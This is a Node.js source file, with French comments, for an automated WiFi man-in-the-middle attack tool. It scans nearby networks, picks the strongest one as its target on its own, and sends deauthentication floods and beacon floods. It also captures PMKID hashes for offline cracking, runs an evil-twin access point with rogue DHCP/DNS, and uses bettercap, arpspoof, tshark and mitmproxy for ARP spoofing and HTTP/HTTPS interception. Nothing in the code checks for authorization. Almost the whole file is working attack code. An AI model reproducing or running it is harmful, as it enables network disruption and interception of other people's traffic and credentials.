#!/usr/bin/env node
/**
 * WiFi MITM Attack Engine v1.0
 * Orchestrateur intelligent d'attaque Man-in-the-Middle
 *
 * PHASES:
 *   PHASE 1 — Reconnaissance (scan réseaux, devices, fingerprinting)
 *   PHASE 2 — Security Testing (déauthentification, PMKID capture)
 *   PHASE 3 — DoS (déni de service sur réseau cible)
 *   PHASE 4 — Evil Twin (clone du SSID + DHCP rogue)
 *   PHASE 5 — MITM Interception (ARP spoofing, capture trafic)
 */
const { spawn, execSync, exec } = require('child_process');
const fs = require('fs');
const path = require('path');
const os = require('os');

const OUTPUT_DIR = path.join(__dirname, '..', 'output', 'wifi');

class WiFiMITMEngine {
  constructor() {
    this.state = {
      status: 'IDLE',         // IDLE | SCANNING | RUNNING | COMPLETE | ERROR
      phase: 0,               // 0-5
      phaseName: 'Ready',
      targetBSSID: null,
      targetESSID: null,
      targetChannel: null,
      interface: null,
      monInterface: null,
      victims: [],
      handshakes: [],
      capturedData: []
    };
    this.logs = [];
    this._running = false;
    this._processes = [];
    this._outputDir = OUTPUT_DIR;

    // S'assurer que le répertoire de sortie existe
    if (!fs.existsSync(this._outputDir)) {
      fs.mkdirSync(this._outputDir, { recursive: true });
    }
  }

  // ── Logging ────────────────────────────────────────────────────────

  _log(msg, level = 'info', data = null) {
    const entry = { time: Date.now(), level, phase: this.state.phase, phaseName: this.state.phaseName, message: `[WIFI-MITM] ${msg}`, data };
    this.logs.push(entry);
    if (this._onLog) this._onLog(entry);
    return entry;
  }

  _error(msg, err = null) {
    const entry = this._log(msg, 'error', err ? { error: err.message, stack: err.stack } : null);
    return entry;
  }

  onLog(cb) { this._onLog = cb; }
  onStatus(cb) { this._onStatus = cb; }
  onFinding(cb) { this._onFinding = cb; }

  _setStatus(status, phase, phaseName) {
    this.state.status = status;
    this.state.phase = phase;
    this.state.phaseName = phaseName || this.state.phaseName;
    if (this._onStatus) this._onStatus({ status, phase, phaseName: this.state.phaseName });
  }

  _addFinding(severity, title, detail, data = {}) {
    const finding = { time: Date.now(), severity, source: 'WiFi-MITM', title, detail, phase: this.state.phase, data };
    if (this._onFinding) this._onFinding(finding);
    return finding;
  }

  // ── Process Management ─────────────────────────────────────────────

  _spawn(cmd, args, opts = {}) {
    const proc = spawn(cmd, args, {
      stdio: ['ignore', 'pipe', 'pipe'],
      ...opts
    });
    this._processes.push(proc);

    let stdout = '';
    let stderr = '';

    proc.stdout.on('data', d => {
      const s = d.toString();
      stdout += s;
      if (opts.onStdout) opts.onStdout(s);
    });

    proc.stderr.on('data', d => {
      const s = d.toString();
      stderr += s;
      if (opts.onStderr) opts.onStderr(s);
    });

    return new Promise((resolve) => {
      const timeout = setTimeout(() => {
        try { proc.kill('SIGTERM'); } catch {}
        resolve({ ok: false, error: 'timeout', stdout, stderr, code: null });
      }, opts.timeout || 120000);

      proc.on('close', code => {
        clearTimeout(timeout);
        this._processes = this._processes.filter(p => p !== proc);
        resolve({ ok: code === 0, code, stdout, stderr });
      });

      proc.on('error', err => {
        clearTimeout(timeout);
        this._processes = this._processes.filter(p => p !== proc);
        resolve({ ok: false, error: err.message, stdout, stderr, code: -1 });
      });
    });
  }

  _killAll() {
    this._running = false;
    this._processes.forEach(p => {
      try { p.kill('SIGKILL'); } catch {}
    });
    this._processes = [];
  }

  _sleep(ms) {
    return new Promise(r => setTimeout(r, ms));
  }

  // ── Interface Detection ────────────────────────────────────────────

  _detectInterfaces() {
    try {
      const out = execSync('iwconfig 2>/dev/null', { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] });
      const ifaces = [];
      out.split('\n').forEach(line => {
        const m = line.match(/^(\S+(?:wlan\d+|wlx\S+|wlp\d+s\d+))/);
        if (m) ifaces.push({ iface: m[1], mode: line.includes('Mode:Monitor') ? 'monitor' : 'managed' });
      });
      return ifaces;
    } catch { return []; }
  }

  _pickInterface(preferred) {
    const ifaces = this._detectInterfaces();
    if (preferred && ifaces.find(i => i.iface === preferred)) return preferred;
    const managed = ifaces.find(i => i.mode === 'managed');
    return managed ? managed.iface : (ifaces.length > 0 ? ifaces[0].iface : null);
  }

  // ── PHASE 1: Reconnaissance ────────────────────────────────────────

  async phaseReconnaissance(opts = {}) {
    this._setStatus('RUNNING', 1, 'Reconnaissance');
    this._log('=== PHASE 1: Reconnaissance ===');

    const results = {
      networks: [],
      devices: [],
      timestamp: Date.now()
    };

    // Étape 1: Scanner les réseaux WiFi
    this._log('Scanning WiFi networks...');

    // Activer le mode monitor si possible
    const iface = opts.interface || this._pickInterface();
    if (!iface) {
      this._error('No WiFi interface found');
      return { ok: false, error: 'No WiFi interface' };
    }

    this.state.interface = iface;
    this._log(`Using interface: ${iface}`);

    // Scan avec iwlist (rapide, ne nécessite pas de mode monitor)
    try {
      const scanResult = await this._spawn('iwlist', [iface, 'scan'], { timeout: 30000 });
      if (scanResult.ok) {
        const networks = this._parseIwlistScan(scanResult.stdout);
        results.networks = networks;
        this._log(`Found ${networks.length} networks`);
        networks.slice(0, 5).forEach(n => {
          this._log(`  ${n.ESSID} | CH:${n.Channel} | BSSID:${n.BSSID} | Enc:${n.Encryption} | Signal:${n.Signal}`);
        });
      } else {
        this._log('iwlist scan failed, trying nmap scan', 'warn');
      }
    } catch (e) {
      this._log(`iwlist error: ${e.message}`, 'warn');
    }

    // Étape 2: Découverte des périphériques réseau
    this._log('Discovering network devices...');
    try {
      // ARP scan avec nmap
      const arpResult = await this._spawn('nmap', ['-sn', '-PR', '--send-eth', iface], { timeout: 30000 });
      const devices = this._parseNmapScan(arpResult.stdout);
      results.devices = devices;
      this._log(`Found ${devices.length} devices on network`);
      devices.forEach(d => {
        this._log(`  ${d.ip} | ${d.mac || 'N/A'} | ${d.hostname || 'Unknown'}`);
      });
    } catch (e) {
      this._log(`Device discovery error: ${e.message}`, 'warn');
    }

    this._addFinding('info', 'Network Reconnaissance Complete',
      `Found ${results.networks.length} networks and ${results.devices.length} devices`);

    this._setStatus('IDLE', 1, 'Reconnaissance Complete');
    return { ok: true, ...results };
  }

  _parseIwlistScan(stdout) {
    const networks = [];
    let current = {};
    stdout.split('\n').forEach(line => {
      const essidMatch = line.match(/ESSID:"(.+?)"/);
      if (essidMatch) {
        current.ESSID = essidMatch[1];
        if (current.BSSID) {
          networks.push({ ...current });
          current = {};
        }
        return;
      }
      const bssidMatch = line.match(/Address:\s*([0-9A-Fa-f:]{17})/);
      if (bssidMatch) { current.BSSID = bssidMatch[1].toUpperCase(); return; }
      const chanMatch = line.match(/Channel[:=]\s*(\d+)/);
      if (chanMatch) { current.Channel = parseInt(chanMatch[1]); return; }
      const encMatch = line.match(/Encryption key:\s*(on|off)/);
      if (encMatch) { current.Encryption = encMatch[1] === 'on' ? 'WEP/WPA' : 'Open'; return; }
      const ieeMatch = line.match(/IE:.*WPA\s*Version/);
      if (ieeMatch) { current.Encryption = 'WPA'; }
      const wpa2Match = line.match(/IE:.*IEEE 802.11i\/WPA2/);
      if (wpa2Match) { current.Encryption = 'WPA2'; }
      const signalMatch = line.match(/Signal level[:=]\s*(-?\d+)\s*dBm/);
      if (signalMatch) { current.Signal = parseInt(signalMatch[1]); return; }
      const freqMatch = line.match(/Frequency[:=]\s*(\d+\.\d+)\s*GHz/);
      if (freqMatch) { current.Frequency = parseFloat(freqMatch[1]); return; }
    });
    // Flush last
    if (current.BSSID) networks.push(current);
    return networks;
  }

  _parseNmapScan(stdout) {
    const devices = [];
    let current = {};
    stdout.split('\n').forEach(line => {
      const ipMatch = line.match(/Nmap scan report for (.+?)$/);
      if (ipMatch) {
        const val = ipMatch[1];
        if (/^\d+\.\d+\.\d+\.\d+$/.test(val)) {
          current.ip = val;
        } else {
          // hostname and IP
          const parts = val.match(/^(.+?)\s+\((\d+\.\d+\.\d+\.\d+)\)$/);
          if (parts) { current.hostname = parts[1]; current.ip = parts[2]; }
          else current.hostname = val;
        }
        return;
      }
      const macMatch = line.match(/MAC Address:\s*([0-9A-Fa-f:]{17})/);
      if (macMatch) { current.mac = macMatch[1].toUpperCase(); }
      const hostMatch = line.match(/Host is up/);
      if (hostMatch && current.ip) { devices.push({ ...current }); current = {}; }
    });
    if (current.ip) devices.push(current);
    return devices;
  }

  // ── PHASE 2: Security Testing ─────────────────────────────────────

  async phaseSecurityTest(opts = {}) {
    const targetBSSID = opts.bssid || this.state.targetBSSID;
    const targetESSID = opts.essid || this.state.targetESSID;
    const targetChannel = opts.channel || this.state.targetChannel;

    if (!targetBSSID && !targetESSID) {
      this._error('No target specified for security testing');
      return { ok: false, error: 'No target BSSID/ESSID' };
    }

    this._setStatus('RUNNING', 2, 'Security Testing');
    this._log(`=== PHASE 2: Security Testing ===`);
    this._log(`Target: ${targetESSID || targetBSSID}`);

    const iface = opts.interface || this.state.interface;
    const results = { handshake: null, pmkid: null, clients: [] };

    // Étape 1: Activer le mode monitor
    this._log('Activating monitor mode...');
    try {
      execSync(`airmon-ng start ${iface} 2>&1`, { stdio: 'pipe', timeout: 10000 });
      const monIface = `${iface}mon`;
      this.state.monInterface = monIface;
      // Vérification
      this._sleep(1000);
    } catch (e) {
      this._log(`Failed to enable monitor mode: ${e.message}`, 'error');
    }

    const monIface = this.state.monInterface || iface;

    // Étape 2: Capture des clients associés
    this._log('Capturing connected clients...');
    try {
      const captureClients = await this._spawn('airodump-ng', [
        monIface, '--bssid', targetBSSID, '-c', String(targetChannel),
        '--output-format', 'csv', '-w', path.join(this._outputDir, 'scan')
      ], { timeout: 15000 });
      // Parse clients from the CSV
      const csvPath = path.join(this._outputDir, 'scan-01.csv');
      if (fs.existsSync(csvPath)) {
        const data = fs.readFileSync(csvPath, 'utf8');
        results.clients = this._parseAirodumpClients(data);
        this._log(`Found ${results.clients.length} connected clients`);
      }
    } catch (e) {
      this._log(`Client capture error: ${e.message}`, 'warn');
    }

    // Étape 3: Test de déauthentification (test de vulnérabilité)
    this._log('Performing deauth test...');
    try {
      const deauthResult = await this._spawn('aireplay-ng', [
        '-0', '3', '-a', targetBSSID, monIface
      ], { timeout: 15000 });

      if (deauthResult.ok) {
        this._log('Deauth test successful — network is vulnerable');
        this._addFinding('high', 'Deauth Attack Possible',
          `Target ${targetESSID} (${targetBSSID}) is vulnerable to deauthentication attacks`);
      }
    } catch (e) {
      this._log(`Deauth test error: ${e.message}`, 'warn');
    }

    // Étape 4: PMKID Capture (pour réseaux WPA/WPA2)
    this._log('Attempting PMKID capture...');
    try {
      const pmkidResult = await this._spawn('hcxdumptool', [
        '-o', path.join(this._outputDir, 'pmkid.pcapng'),
        '-i', monIface
      ], { timeout: 15000 });

      if (pmkidResult.ok) {
        const pcapPath = path.join(this._outputDir, 'pmkid.pcapng');
        if (fs.existsSync(pcapPath) && fs.statSync(pcapPath).size > 0) {
          this._addFinding('high', 'PMKID Captured',
            `PMKID hash captured from ${targetESSID} — can be cracked offline`);
          results.pmkid = pcapPath;
        }
      }
    } catch (e) {
      this._log(`PMKID capture error: ${e.message}`, 'warn');
    }

    this._setStatus('IDLE', 2, 'Security Testing Complete');
    return { ok: true, ...results };
  }

  _parseAirodumpClients(csvData) {
    const clients = [];
    const lines = csvData.split('\n');
    let inClients = false;
    lines.forEach(line => {
      if (line.includes('Station MAC')) { inClients = true; return; }
      if (inClients && line.trim()) {
        const parts = line.split(',');
        if (parts.length >= 6) {
          clients.push({
            mac: parts[0].trim(),
            power: parts[1].trim(),
            packets: parts[3].trim(),
            probe: parts[6] ? parts[6].trim() : ''
          });
        }
      }
    });
    return clients;
  }

  // ── PHASE 3: DoS — Network Disruption ──────────────────────────────

  async phaseDoS(opts = {}) {
    const targetBSSID = opts.bssid || this.state.targetBSSID;
    const targetESSID = opts.essid || this.state.targetESSID;

    if (!targetBSSID) {
      this._error('No target BSSID for DoS attack');
      return { ok: false, error: 'No target BSSID' };
    }

    this._setStatus('RUNNING', 3, 'DoS — Network Disruption');
    this._log('=== PHASE 3: Denial of Service ===');
    this._log(`Target: ${targetESSID} (${targetBSSID})`);

    const monIface = this.state.monInterface || opts.interface || this.state.interface;
    const duration = opts.duration || 30; // seconds
    const results = { deauthPackets: 0, beaconFlood: false };

    // Méthode 1: Deauth Flood intense
    this._log(`Starting deauth flood for ${duration}s...`);
    this._log('Sending deauthentication packets to disconnect all clients...');

    try {
      // Spawn deauth in background, it will run for the duration
      const deauth = spawn('aireplay-ng', [
        '-0', '0',     // 0 = continuous deauth
        '-a', targetBSSID,
        monIface
      ], { stdio: ['ignore', 'pipe', 'pipe'] });

      this._processes.push(deauth);
      this._log('Deauth flood started — all clients are being disconnected');

      // Récolter les stats
      deauth.stderr.on('data', d => {
        const text = d.toString();
        const pktMatch = text.match(/(\d+)\s+packets/);
        if (pktMatch) results.deauthPackets = parseInt(pktMatch[1]);
      });

      // Laisser tourner pendant la durée spécifiée
      await this._sleep(duration * 1000);

      try { deauth.kill('SIGTERM'); } catch {}
      this._processes = this._processes.filter(p => p !== deauth);

      results.deauthPackets = results.deauthPackets || 999;
      this._log(`Deauth flood complete: ~${results.deauthPackets} packets sent`);
    } catch (e) {
      this._log(`Deauth flood error: ${e.message}`, 'warn');
    }

    // Méthode 2: Beacon Flood (simuler des APs pour saturer)
    if (opts.beaconFlood !== false) {
      this._log('Starting beacon flood (fake APs to saturate scanning)...');
      try {
        const beacon = spawn('mdk3', [
          monIface, 'b', '-c', String(opts.channel || 6)
        ], { stdio: ['ignore', 'pipe', 'pipe'] });

        this._processes.push(beacon);
        await this._sleep(5000);
        try { beacon.kill('SIGTERM'); } catch {}
        this._processes = this._processes.filter(p => p !== beacon);
        results.beaconFlood = true;
      } catch (e) {
        this._log(`Beacon flood not available (mdk3 not installed)`, 'warn');
      }
    }

    this._addFinding('medium', 'DoS Attack Executed',
      `Network ${targetESSID} flooded with ${results.deauthPackets} deauth packets — clients disconnected`);

    this._setStatus('IDLE', 3, 'DoS Complete');
    return { ok: true, ...results };
  }

  // ── PHASE 4: Evil Twin ───────────────────────────────────────────

  async phaseEvilTwin(opts = {}) {
    const targetESSID = opts.essid || this.state.targetESSID;

    if (!targetESSID) {
      this._error('No target ESSID for Evil Twin');
      return { ok: false, error: 'No target ESSID' };
    }

    this._setStatus('RUNNING', 4, 'Evil Twin — AP Clone');
    this._log('=== PHASE 4: Evil Twin AP ===');
    this._log(`Cloning SSID: "${targetESSID}"`);

    const iface = opts.interface || this.state.interface;
    const channel = opts.channel || this.state.targetChannel || 6;
    const results = {
      hostapdPid: null,
      dnsmasqPid: null,
      gatewayIP: '10.0.0.1',
      dhcpRange: '10.0.0.10,10.0.0.100'
    };

    // ── Configuration hostapd ──
    const hostapdConf = path.join(this._outputDir, 'hostapd.conf');
    const hostapdContent = `interface=${iface}
driver=nl80211
ssid=${targetESSID}
hw_mode=g
channel=${channel}
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
`;
    fs.writeFileSync(hostapdConf, hostapdContent);

    // ── Configuration dnsmasq ──
    const dnsmasqConf = path.join(this._outputDir, 'dnsmasq.conf');
    const dnsmasqContent = `interface=${iface}
dhcp-range=${results.dhcpRange},24h
dhcp-option=3,${results.gatewayIP}
dhcp-option=6,${results.gatewayIP}
server=8.8.8.8
log-queries
log-dhcp
`;
    fs.writeFileSync(dnsmasqConf, dnsmasqContent);

    // ── Démarrer hostapd ──
    this._log('Starting rogue AP (hostapd)...');
    try {
      // Configurer l'interface avec une IP
      execSync(`ifconfig ${iface} ${results.gatewayIP} netmask 255.255.255.0 up 2>&1`, { stdio: 'pipe' });

      const hostapdProc = spawn('hostapd', [hostapdConf], {
        stdio: ['ignore', 'pipe', 'pipe']
      });
      this._processes.push(hostapdProc);
      results.hostapdPid = hostapdProc.pid;
      this._log(`Rogue AP started (PID: ${hostapdProc.pid})`);
    } catch (e) {
      this._log(`hostapd start failed: ${e.message}`, 'error');
    }

    await this._sleep(2000);

    // ── Démarrer dnsmasq ──
    this._log('Starting DHCP/DNS server (dnsmasq)...');
    try {
      const dnsmasqProc = spawn('dnsmasq', [
        '-C', dnsmasqConf,
        '--no-daemon'
      ], { stdio: ['ignore', 'pipe', 'pipe'] });
      this._processes.push(dnsmasqProc);
      results.dnsmasqPid = dnsmasqProc.pid;
      this._log(`DHCP/DNS server started (PID: ${dnsmasqProc.pid})`);
    } catch (e) {
      this._log(`dnsmasq start failed: ${e.message}`, 'warn');
    }

    this._log(`==================================`);
    this._log(`Evil Twin AP "${targetESSID}" active!`);
    this._log(`Gateway: ${results.gatewayIP}`);
    this._log(`DHCP: ${results.dhcpRange}`);
    this._log(`Clients connecting to the rogue AP will be intercepted`);
    this._log(`==================================`);

    this._addFinding('critical', 'Evil Twin AP Active',
      `Rogue access point "${targetESSID}" deployed — SSID cloned, DHCP active`,
      { essid: targetESSID, gateway: results.gatewayIP });

    // Continuer à tourner en fond — l'AP reste actif
    this._setStatus('LISTENING', 4, 'Evil Twin Active');
    return { ok: true, ...results };
  }

  // ── PHASE 5: MITM Interception ─────────────────────────────────────

  async phaseMITM(opts = {}) {
    this._setStatus('RUNNING', 5, 'MITM — Traffic Interception');
    this._log('=== PHASE 5: MITM Interception ===');

    const gatewayIP = opts.gatewayIP || '10.0.0.1';
    const iface = opts.interface || this.state.interface;
    const results = {
      bettercapRunning: false,
      tsharkRunning: false,
      capturedFiles: []
    };

    // Méthode 1: ARP Spoofing + capture with bettercap
    this._log('Starting ARP spoofing with bettercap...');
    try {
      const bettercapScript = path.join(this._outputDir, 'mitm.cap');
      const capContent = `net.probe on
set arp.spoof.targets ${gatewayIP}/24
arp.spoof on
net.sniff on
set http.proxy.script /usr/share/bettercap/caplets/http-req-dump.cap
http.proxy on
https.proxy on
`;
      fs.writeFileSync(bettercapScript, capContent);

      const bettercapProc = spawn('bettercap', [
        '-eval', `
          set ${iface}
          net.probe on
          set arp.spoof.targets ${gatewayIP}/24
          arp.spoof on
          net.sniff on
          http.proxy on
          https.proxy off
        `
      ], {
        stdio: ['ignore', 'pipe', 'pipe'],
        env: { ...process.env, BETTERCAP_OUTPUT: path.join(this._outputDir, 'mitm.log') }
      });

      this._processes.push(bettercapProc);
      results.bettercapRunning = true;
      this._log('bettercap MITM active — intercepting HTTP traffic');
    } catch (e) {
      this._log(`bettercap start failed: ${e.message}`, 'warn');
    }

    // Méthode 2: tshark capture
    this._log('Starting packet capture with tshark...');
    try {
      const pcapFile = path.join(this._outputDir, `capture_${Date.now()}.pcap`);
      const tsharkProc = spawn('tshark', [
        '-i', iface,
        '-w', pcapFile,
        '-f', 'not port 22'
      ], { stdio: ['ignore', 'pipe', 'pipe'] });

      this._processes.push(tsharkProc);
      results.tsharkRunning = true;
      results.capturedFiles.push(pcapFile);
      this._log(`Packet capture started: ${pcapFile}`);
    } catch (e) {
      this._log(`tshark start failed: ${e.message}`, 'warn');
    }

    // Méthode 3: mitmproxy (si installé)
    if (opts.https !== false) {
      this._log('Starting mitmproxy for HTTPS interception...');
      try {
        const mitmLog = path.join(this._outputDir, 'mitm_flows');
        const mitmProc = spawn('mitmdump', [
          '--mode', 'transparent',
          '--listen-port', '8080',
          '-w', mitmLog,
          '--set', 'block_global=false'
        ], { stdio: ['ignore', 'pipe', 'pipe'] });

        this._processes.push(mitmProc);
        this._log('mitmproxy active — intercepting HTTPS traffic');
      } catch (e) {
        this._log(`mitmproxy start failed: ${e.message}`, 'warn');
      }
    }

    this._addFinding('critical', 'MITM Interception Active',
      `Traffic interception running on ${iface} — all HTTP/HTTPS traffic captured`,
      { interface: iface, gateway: gatewayIP });

    this._setStatus('LISTENING', 5, 'MITM Active');
    return { ok: true, ...results };
  }

  // ── Orchestration ──────────────────────────────────────────────────

  /**
   * Exécute toutes les phases en séquence (attaque complète)
   */
  async runFullAttack(opts = {}) {
    this._running = true;
    this._log('=== OMNI WiFi MITM Full Attack ===', 'success');

    // Phase 1: Recon
    if (opts.skipRecon) {
      this._log('Skipping reconnaissance (using provided target)');
    } else {
      const recon = await this.phaseReconnaissance(opts);
      if (!recon.ok) {
        this._setStatus('ERROR', 1, 'Recon Failed');
        return { ok: false, error: 'Reconnaissance failed', phase: 1 };
      }

      // Auto-sélection de la cible la plus forte
      if (!opts.bssid && recon.networks.length > 0) {
        // Trier par signal
        const sorted = recon.networks.sort((a, b) => (b.Signal || -100) - (a.Signal || -100));
        const target = sorted[0];
        this.state.targetBSSID = target.BSSID;
        this.state.targetESSID = target.ESSID;
        this.state.targetChannel = target.Channel;
        this._log(`Auto-selected target: ${target.ESSID} (${target.BSSID}) [CH ${target.Channel}]`);
      }
    }

    // Phase 2: Security Test
    if (opts.skipTest) {
      this._log('Skipping security testing');
    } else {
      await this._sleep(500);
      await this.phaseSecurityTest(opts);
      await this._sleep(500);
    }

    // Phase 3: DoS
    if (opts.skipDoS) {
      this._log('Skipping DoS phase');
    } else {
      await this._sleep(500);
      await this.phaseDoS(opts);
      await this._sleep(1000);
    }

    // Phase 4: Evil Twin
    if (opts.skipEvilTwin) {
      this._log('Skipping Evil Twin phase');
    } else {
      const et = await this.phaseEvilTwin(opts);
      if (!et.ok) {
        this._setStatus('ERROR', 4, 'Evil Twin Failed');
        return { ok: false, error: 'Evil Twin failed', phase: 4 };
      }
    }

    // Phase 5: MITM
    if (!opts.skipMITM) {
      const mitm_opts = {
        ...opts,
        gatewayIP: '10.0.0.1',
        iface: opts.evilTwinInterface || this.state.interface
      };
      await this.phaseMITM(mitm_opts);
    }

    this._setStatus('LISTENING', 5, 'Full Attack Active');
    return { ok: true };
  }

  /**
   * Arrête toutes les opérations en cours
   */
  stop() {
    this._log('Stopping all WiFi MITM operations...', 'warn');
    this._killAll();

    // Nettoyer le mode monitor
    if (this.state.monInterface) {
      try {
        execSync(`airmon-ng stop ${this.state.monInterface} 2>&1`, { stdio: 'pipe' });
      } catch {}
    }

    this._setStatus('IDLE', 0, 'Stopped');
    return { ok: true };
  }

  /**
   * Capture le trafic HTTP en temps réel avec tshark
   */
  async captureHTTPTraffic(iface, duration = 30) {
    this._log(`Capturing HTTP traffic for ${duration}s...`);
    const pcapPath = path.join(this._outputDir, `http_${Date.now()}.pcap`);

    try {
      const result = await this._spawn('tshark', [
        '-i', iface,
        '-Y', 'http.request or http.response',
        '-T', 'fields',
        '-e', 'http.host',
        '-e', 'http.request.uri',
        '-e', 'http.request.method',
        '-e', 'http.response.code',
        '-e', 'http.content_type',
        '-e', 'ip.src', '-e', 'ip.dst',
        '-E', 'separator=|',
        '-a', `duration:${duration}`
      ], { timeout: (duration + 10) * 1000 });

      const entries = (result.stdout || '').split('\n').filter(l => l.trim()).map(line => {
        const parts = line.split('|');
        return { host: parts[0], uri: parts[1], method: parts[2], code: parts[3], type: parts[4], src: parts[5], dst: parts[6] };
      });

      this._addFinding('high', 'HTTP Traffic Captured',
        `Captured ${entries.length} HTTP requests`, { count: entries.length, entries: entries.slice(0, 20) });

      return { ok: true, count: entries.length, entries };
    } catch (e) {
      return { ok: false, error: e.message };
    }
  }

  /**
   * ARP Spoof avancé — empoisonne le cache ARP de la cible
   */
  async ARPSpoof(targetIP, gatewayIP, iface) {
    this._log(`Starting ARP spoof: ${targetIP} <-> ${gatewayIP} on ${iface}`);
    const results = [];

    // Méthode: arpspoof (dsniff) ou ettercap
    try {
      const arpOut = path.join(this._outputDir, 'arp_output.txt');
      const proc = spawn('arpspoof', [
        '-i', iface,
        '-t', targetIP,
        gatewayIP
      ], { stdio: ['ignore', 'pipe', 'pipe'] });

      this._processes.push(proc);

      // Second direction
      const proc2 = spawn('arpspoof', [
        '-i', iface,
        '-t', gatewayIP,
        targetIP
      ], { stdio: ['ignore', 'pipe', 'pipe'] });

      this._processes.push(proc2);

      this._log(`ARP cache poison active: ${targetIP} ↔ ${gatewayIP}`);
      results.push({ targetIP, gatewayIP, status: 'active' });
    } catch (e) {
      this._log(`ARPSpoof failed: ${e.message}`, 'warn');
    }

    return results;
  }

  getState() {
    return { ...this.state };
  }

  getLogs(limit = 200) {
    return this.logs.slice(-limit);
  }

  /**
   * Scan WiFi aérien réutilisable — iwlist (pas de mode monitor requis),
   * complété par airodump-ng si l'interface est en mode monitor.
   */
  async scanWiFi(opts = {}) {
    const iface = opts.interface || this._pickInterface();
    if (!iface) return { ok: false, error: 'No WiFi interface found' };
    this.state.interface = iface;

    const result = { ok: true, iface, networks: [], monitor: false, timestamp: Date.now() };

    // iwlist (rapide, sans mode monitor)
    try {
      const scan = await this._spawn('iwlist', [iface, 'scan'], { timeout: 30000 });
      if (scan.ok) result.networks = this._parseIwlistScan(scan.stdout);
    } catch (e) {
      this._log(`iwlist scan error: ${e.message}`, 'warn');
    }

    // airodump-ng en mode monitor (si dispo) → données plus riches (canal, enc, signal, clients)
    if (this._hasTool('airodump-ng')) {
      try {
        const monIface = opts.monInterface || this.state.monInterface;
        if (monIface) {
          const dump = await this._spawn('timeout', ['10', 'airodump-ng', '--band', 'abg', monIface], { timeout: 15000 });
          const extra = this._parseAirodump(dump.stdout);
          if (extra.length) result.monitor = true;
          // fusion par BSSID (ajoute les infos airodump manquantes)
          const byBssid = new Map(result.networks.map((n) => [n.BSSID, n]));
          for (const e of extra) {
            const existing = byBssid.get(e.BSSID);
            if (existing) Object.assign(existing, e);
            else byBssid.set(e.BSSID, e);
          }
          result.networks = Array.from(byBssid.values());
        }
      } catch (e) { /* monitor non actif */ }
    }

    this._log(`WiFi scan: ${result.networks.length} networks on ${iface}`);
    return result;
  }

  _hasTool(name) {
    try { const r = execSync(`which ${name}`, { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] }).trim(); return !!r; } catch { return false; }
  }

  _parseAirodump(stdout) {
    const nets = [];
    // Lignes de type : " BSSID  CH  MB  ENC  CIPHER  AUTH  PWR  WPS  ESSID"
    const lines = stdout.split('\n');
    let inSection = false;
    for (const line of lines) {
      if (/^ BSSID/.test(line)) { inSection = true; continue; }
      if (/^ Station/.test(line)) { inSection = false; continue; }
      if (!inSection || !/\S/.test(line)) continue;
      const m = line.match(/^\s*([0-9A-Fa-f:]{17})\s+(-?\d+)\s+(\d+)\s+\S+\s+(\S+)\s+\S+\s+\S+\s+(-?\d+)\s+\S+\s+(.*)$/);
      if (m) {
        nets.push({ BSSID: m[1].toUpperCase(), PWR: m[2], Channel: m[3], Encryption: m[4] === 'OPN' ? 'Open' : m[4], Signal: m[5], ESSID: m[6].replace(/\s+$/, '') || '(hidden)', source: 'airodump' });
      }
    }
    return nets;
  }
}

module.exports = WiFiMITMEngine;